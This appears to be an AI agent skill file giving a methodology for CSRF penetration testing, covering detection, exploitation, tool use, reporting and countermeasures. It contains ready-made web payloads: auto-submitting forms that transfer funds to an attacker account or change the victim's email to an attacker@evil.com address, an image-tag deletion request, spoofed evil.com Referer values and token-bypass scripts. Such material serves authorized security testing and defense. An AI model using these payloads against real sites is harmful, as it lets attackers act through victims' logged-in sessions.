---
name: csrf-testing
description: "Professional techniques and methodology for CSRF (Cross-Site Request Forgery) testing."
metadata:
  version: "1.0.0"
  tags: [penetration-testing, red-team]
---

# CSRF (Cross-Site Request Forgery) Testing

## Overview

CSRF (Cross-Site Request Forgery) is an attack technique that abuses a user's logged-in state to perform unauthorized operations. This skill provides methods for detecting, exploiting, and preventing CSRF vulnerabilities.

## Vulnerability Principle

- The attacker induces the user to visit a malicious page
- The malicious page automatically sends requests to the target website
- The browser automatically carries the user's authentication information (Cookie, Session)
- The target website mistakenly believes it is a legitimate user action

## Testing Methods

### 1. Identify Sensitive Operations

- Password change
- Email change
- Transfer operations
- Permission changes
- Data deletion
- Status updates

### 2. Detect CSRF Token

**Check whether Token protection exists:**
```html
<!-- Token protection present -->
<form method="POST" action="/change-password">
  <input type="hidden" name="csrf_token" value="abc123">
  <input type="password" name="new_password">
</form>

<!-- No Token protection - CSRF risk exists -->
<form method="POST" action="/change-email">
  <input type="email" name="new_email">
</form>
```

### 3. Verify Token Validity

**Test whether the Token is predictable:**
- Is the Token based on a timestamp?
- Is the Token based on the user ID?
- Can the Token be reused?
- Is the Token shared across multiple requests?

### 4. Check Referer Validation

**Test whether the Referer check can be bypassed:**
```javascript
// Normal request
Referer: https://target.com/change-password

// Test bypass
Referer: https://target.com.evil.com
Referer: https://evil.com/?target.com
Referer: (empty)
```

## Exploitation Techniques

### Basic CSRF Attack

**Auto-submitting HTML form:**
```html
<form action="https://target.com/api/transfer" method="POST" id="csrf">
  <input type="hidden" name="to" value="attacker_account">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('csrf').submit();</script>
```

### JSON CSRF

**Bypass Content-Type check:**
```html
<!-- Submit JSON using a form -->
<form action="https://target.com/api/update" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
```

### GET Request CSRF

**Exploit GET requests to attack:**
```html
<img src="https://target.com/api/delete?id=123">
```

## Bypass Techniques

### Token Bypass

**If the Token is in a Cookie:**
```javascript
// If the Token exists in both the Cookie and the form
// You can try submitting only the Token from the Cookie
fetch('https://target.com/api/action', {
  method: 'POST',
  credentials: 'include',
  body: 'action=delete&id=123'
  // Does not include the csrf_token parameter; relies on the Cookie
});
```

### SameSite Cookie Bypass

**Exploit subdomains:**
- If SameSite=Lax, GET requests can still carry cookies
- Exploit subdomains to attack

### Double Submit Cookie

**Bypass Token validation:**
```html
<!-- If the Token is in a Cookie and the validation logic is flawed -->
<form action="https://target.com/api/action" method="POST">
  <input type="hidden" name="csrf_token" value="">
  <script>
    // Read the Token from the Cookie
    document.cookie.split(';').forEach(c => {
      if(c.trim().startsWith('csrf_token=')) {
        document.querySelector('input[name="csrf_token"]').value = 
          c.split('=')[1];
      }
    });
  </script>
</form>
```

## Tool Usage

### Burp Suite

**Use the CSRF PoC generator:**
1. Intercept the target request
2. Right-click → Engagement tools → Generate CSRF PoC
3. Test the generated PoC

### OWASP ZAP

```bash
# Use ZAP for CSRF scanning
zap-cli quick-scan --self-contained --start-options '-config api.disablekey=true' http://target.com
```

## Verification and Reporting

### Verification Steps

1. Confirm that the target operation has no CSRF Token protection
2. Construct a malicious request and verify it can be executed
3. Assess impact (data leakage, privilege escalation, financial loss, etc.)
4. Record a complete POC

### Report Key Points

- Vulnerability location and affected operations
- Attack scenario and scope of impact
- Complete exploitation steps and PoC
- Remediation recommendations (CSRF Token, SameSite Cookie, Referer validation, etc.)

## Countermeasures

### Recommended Solutions

1. **CSRF Token**
   - Each form contains a unique Token
   - Token stored in the Session
   - Verify Token validity

2. **SameSite Cookie**
   ```javascript
   Set-Cookie: session=abc123; SameSite=Strict; Secure
   ```

3. **Double Submit Cookie**
   - Token exists in both the Cookie and the form
   - Verify that the two match

4. **Referer Validation**
   - Verify whether the Referer is same-origin
   - Pay attention to handling of empty Referer

## Notes

- Perform only in authorized testing environments
- Avoid actual impact on user accounts
- Record all testing steps
- Consider behavioral differences across browsers
